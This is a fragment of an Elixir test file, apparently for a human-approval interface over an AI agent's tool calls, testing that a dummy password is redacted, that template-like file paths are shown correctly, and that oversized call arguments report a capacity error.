      B.command(c.backend, "agent", c.scope, :agent_detail, %{
        "run_id" => c.item["run_id"],
        "node_id" => c.card["agent_id"]
      })

    refute inspect(detail["operations"] || detail, limit: :infinity) =~ "password=hunter2"
    answer(c, "deny")
  end

  for {name, path} <- [{"template", "{{cookiecutter.slug}}/a.md"}, {"blank", " {{x}}/a.md"}] do
    test "a file whose name begins like JSON is named, not the tool: #{name}" do
      args = %{"path" => unquote(path), "content" => String.duplicate("a line\n", 1_000)}
      c = waiting(unquote(name), "write_file", args, mode: "read_only")
      [run] = B.workspace(c.backend, c.scope)["runs"]
      assert [%{"text" => text}] = run["needs_you"]
      assert text =~ String.trim(unquote(path))
      answer(c, "deny")
    end
  end

  test "a call too large to open says so and can still be answered" do
    content = String.duplicate("x", 4_050_000)
    args = %{"path" => "huge.txt", "content" => content}
    c = waiting("huge-file", "write_file", args, mode: "read_only")
    ref = c.card["arguments_detail_ref"]
    assert ref["total_bytes"] > 4_000_000

    assert %{"state" => "error", "error" => %{"code" => "capacity_exceeded"}} =
             page(c, ref["id"])

    answer(c, "deny")
  end
end
